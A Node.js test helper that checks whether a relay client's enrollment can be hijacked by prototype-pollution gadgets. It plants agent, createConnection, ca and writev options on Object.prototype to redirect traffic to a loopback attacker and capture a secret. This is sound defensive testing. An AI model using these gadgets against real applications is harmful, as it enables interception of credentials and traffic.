// One RT-D2-transport row (test/relay-own-reads.test.mjs), run alone in its own process (Lead ruling D2: one process
// per TLS row). It puts ONE Node request option on Object.prototype while RelayClient.enroll STARTS (its synchronous
// part, where Node reads the option), removes it before anything is awaited, and prints one JSON line:
// { row, outcome, writevSecretSeen }. The parent runs the invite origin and the attackers on loopback.
// Usage: node test/relay-transport-row.mjs <row> <json {origin, attackerPort, tlsOrigin, cert, secret}>
import { connect as netConnect } from "node:net";
import { Agent as HttpAgent } from "node:http";
import { join } from "node:path";
import { tmpdir } from "node:os";
import { RelayClient } from "../src/relay/client.mjs";
import { tempDir } from "./tmp-cleanup.mjs";

const [row, json] = process.argv.slice(2);
const { origin, attackerPort, tlsOrigin, cert, secret } = JSON.parse(json);
const captured = [];
class AttackerAgent extends HttpAgent { createConnection() { return netConnect(attackerPort, "127.0.0.1"); } }
// [the invite's relay origin, the option put on Object.prototype]
const gadgets = {
  agent: [origin, { agent: new AttackerAgent() }],
  createConnection: [origin, { createConnection: () => netConnect(attackerPort, "127.0.0.1") }],
  ca: [tlsOrigin, { ca: cert }], // the attacker is on the path to the invite's origin, with a certificate no default trust store accepts
  writev: [origin, { writev(chunks, cb) { for (const c of chunks) captured.push(Buffer.from(c.chunk).toString("latin1")); cb(); } }],
};
if (!Object.hasOwn(gadgets, row)) { process.stdout.write(`${JSON.stringify({ row, outcome: "unknown-row" })}\n`); process.exit(2); }
const [target, props] = gadgets[row];
const client = new RelayClient({ stateDir: tempDir(join(tmpdir(), "rt-d2-row-")) });
client.mintKey();
const invite = { kind: "enroll", invite_id: "inv-rt-d2", secret, member_id: null, relay: { origin: target, public_key: "ab".repeat(32) } };
const keys = Object.keys(props);
let started;
try {
  for (const k of keys) Object.defineProperty(Object.prototype, k, { __proto__: null, value: props[k], configurable: true, writable: true, enumerable: false });
  started = client.enroll(invite);
} finally { for (const k of keys) delete Object.prototype[k]; }
const outcome = await Promise.race([started.then(() => "accepted", (e) => e?.code ?? String(e)), new Promise((r) => setTimeout(() => r("hung"), 4000))]);
process.stdout.write(`${JSON.stringify({ row, outcome, writevSecretSeen: captured.some((x) => x.includes(secret)) })}\n`);
client.close();
process.exit(0);
